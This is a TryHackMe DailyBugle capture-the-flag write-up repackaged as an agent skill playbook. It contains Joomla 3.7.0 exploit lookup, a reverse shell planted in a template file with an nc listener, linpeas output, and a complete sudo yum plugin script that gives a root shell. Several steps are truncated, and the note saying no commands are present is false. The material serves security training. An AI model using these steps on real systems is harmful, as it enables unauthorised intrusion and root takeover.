---
id: challenge-dailybugle-anthares-writeups-e1aa69
name: DailyBugle - Anthares WriteUps
description: > Source: https://anthares101.com/TryHackMe%21/DailyBugle/ # DailyBugle [Link to the room](https://tryhackme.com/room/dailybugle)
category: web
triggers: [dailybugle - anthares writeups, web, dailybugle, anthares, writeups]
tools: [curl]
artifacts: [.xml, .txt, .conf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups2-2026-12-03-ac0e1f72054d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# DailyBugle - Anthares WriteUps

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups2-2026-12-03-ac0e1f72054d.json` (`TECH-7D61B97354FC4C69`)
**Source validation:** `imported`

## When to use

- DailyBugle - Anthares WriteUps
- web

## Steps

### 1. Let's start

The first question is about who robbed the bank, the answer is in the first article of the webpage: `spiderman` lul. Next the Joomla version, i just checked `/administrator/manifests/files/joomla.xml` to get that the version being used is `3.7.0`. Looking it in `searchsploit` looks like we can work with that: ┌──(kali㉿kali)-[~] └─$ searchsploit joomla 3.7.0 ---------------------------------------------- --------------------------------- Exploit Title | Path ---------------------------------------------- --------------------------------- Joomla! 3.7.0 - 'com_fields' SQL Injection | php/webapps/42033.txt Joomla! Component Easydiscuss < 4.0.21 - Cros | php/webapps/43488.txt --------------------

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. Getting access

Now i can login to the admin page but what i really want is a reverse shell. If i go to templates and click in one of the available one to edit the `index.php` file (Url of the file i edited: http:///administrator/index.php?option=com_templates&view=template&id=503&file=aG9tZQ==) with a reverse shell. Now setting up `netcat`: `nc -lnvp 8080` and visiting http:///templates/beez3/ gave me a shell nice.

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. Privesc to user

Now we need to get privs, i ran `linpeas` and some maunal enumeration and got some interesting things: [+] Checking sudo tokens [i] https://book.hacktricks.xyz/linux-unix/privilege-escalation#reusing-sudo-tokens /proc/sys/kernel/yama/ptrace_scope is enabled (0) [+] Users with console jjameson:x:1000:1000:Jonah Jameson:/home/jjameson:/bin/bash root:x:0:0:root:/root:/bin/bash [+] Files with capabilities (limited to 50): /usr/bin/newgidmap = cap_setgid+ep /usr/bin/newuidmap = cap_setuid+ep /usr/bin/ping = cap_net_admin,cap_net_raw+p /usr/sbin/clockdiff = cap_net_raw+p /usr/sbin/suexec = cap_setgid,cap_setuid+ep [+] Unexpected in root /.autorelabel [+] Mails (limit 50) 9244504 0 -rw-rw---- 1 jja

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. Privesc to root

Well the first thing i tried was `sudo -l` and got something funny: User jjameson may run the following commands on dailybugle: (ALL) NOPASSWD: /usr/bin/yum So i can use `yum` as `sudo`. According with https://gtfobins.github.io/gtfobins/yum/ that is exploitable so i tried the custom plugin method: TF=$(mktemp -d) cat >$TF/x<<EOF [main] plugins=1 pluginpath=$TF pluginconfpath=$TF EOF cat >$TF/y.conf<<EOF [main] enabled=1 EOF cat >$TF/y.py<<EOF import os import yum from yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE requires_api_version='2.1' def init_hook(conduit): os.execl('/bin/sh','/bin/sh') EOF sudo yum -c $TF/x --enableplugin=y After executing that i got a root shell and

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
